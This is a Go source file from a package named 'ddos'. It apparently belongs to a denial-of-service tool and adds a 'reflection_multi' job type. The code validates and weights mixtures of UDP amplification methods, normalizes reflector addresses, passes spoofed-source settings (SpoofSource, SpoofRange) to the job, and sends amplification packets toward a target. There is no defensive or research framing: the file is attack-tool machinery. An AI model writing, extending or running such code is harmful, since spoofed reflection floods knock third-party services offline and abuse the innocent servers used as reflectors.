package ddos

import (
	"fmt"
	"strings"
)

const maxReflectionVectors = 32

func pickReflectionVector(vs []VectorSpec, attempt int) (VectorSpec, error) {
	if len(vs) == 0 {
		return VectorSpec{}, fmt.Errorf("reflection_multi requires at least one vector")
	}
	total := 0
	for _, v := range vs {
		w := v.Weight
		if w <= 0 {
			w = 1
		}
		if w > 1000000 {
			return VectorSpec{}, fmt.Errorf("reflection vector weight exceeds 1000000")
		}
		total += w
	}
	if attempt < 0 {
		attempt = -attempt
	}
	pick := attempt % total
	for _, v := range vs {
		w := v.Weight
		if w <= 0 {
			w = 1
		}
		if pick < w {
			return v, nil
		}
		pick -= w
	}
	return VectorSpec{}, fmt.Errorf("failed to select reflection vector")
}

// ValidateReflectionMultiRequest validates a weighted mixture of the existing
// UDP reflection methods. Reflectors must carry explicit ports because different
// vector protocols have different default ports. Per-vector Options are fully
// validated by the same path as standalone amplification jobs.
func ValidateReflectionMultiRequest(req *JobRequest) error {
	if len(req.Reflectors) == 0 {
		return fmt.Errorf("%w: reflection_multi requires reflectors", ErrInvalid)
	}
	if len(req.Reflectors) > maxReflectors {
		return fmt.Errorf("%w: too many reflectors (max %d)", ErrInvalid, maxReflectors)
	}
	normalized := make([]string, 0, len(req.Reflectors))
	seen := make(map[string]bool, len(req.Reflectors))
	for _, raw := range req.Reflectors {
		n, _, port, err := parseReflector(raw, 0)
		if err != nil {
			return fmt.Errorf("%w: %v", ErrInvalid, err)
		}
		if port == 0 {
			return fmt.Errorf("%w: reflection_multi reflectors must include explicit ports (e.g. IPv4:port)", ErrInvalid)
		}
		if !seen[n] {
			seen[n] = true
			normalized = append(normalized, n)
		}
	}
	req.Reflectors = normalized
	if len(req.Vectors) == 0 || len(req.Vectors) > maxReflectionVectors {
		return fmt.Errorf("%w: reflection_multi vectors must contain 1..%d entries", ErrInvalid, maxReflectionVectors)
	}
	for i, v := range req.Vectors {
		m := strings.ToLower(strings.TrimSpace(v.Method))
		if !IsAmplificationMethod(m) {
			return fmt.Errorf("%w: reflection_multi vector %d method %q is not a UDP reflection method", ErrInvalid, i, v.Method)
		}
		if v.Weight > 1000000 {
			return fmt.Errorf("%w: reflection_multi vector %d weight exceeds 1000000", ErrInvalid, i)
		}
		weight := v.Weight
		if weight <= 0 {
			weight = 1
		}
		probe := JobRequest{
			Target: req.Target, Method: m, Options: v.Options,
			Reflectors: normalized, SpoofSource: req.SpoofSource, SpoofRange: req.SpoofRange,
		}
		if err := ValidateAmplificationRequest(&probe, m); err != nil {
			return fmt.Errorf("%w: reflection_multi vector %d (%s): %v", ErrInvalid, i, m, err)
		}
		req.SpoofSource, req.SpoofRange = probe.SpoofSource, probe.SpoofRange
		req.Vectors[i] = VectorSpec{Method: m, Weight: weight, Options: v.Options}
	}
	return nil
}

func sendReflectionMulti(j *job) (int, error) {
	attempt := int(j.sent.Load())
	if attempt > 0 {
		attempt--
	}
	v, err := pickReflectionVector(j.req.Vectors, attempt)
	if err != nil {
		return 0, err
	}
	cr := j.req
	cr.Method = v.Method
	cr.Options = v.Options
	cr.Vectors = nil
	child := &job{req: cr}
	child.sent.Store(int64(attempt))
	return sendAmplificationPacket(child)
}
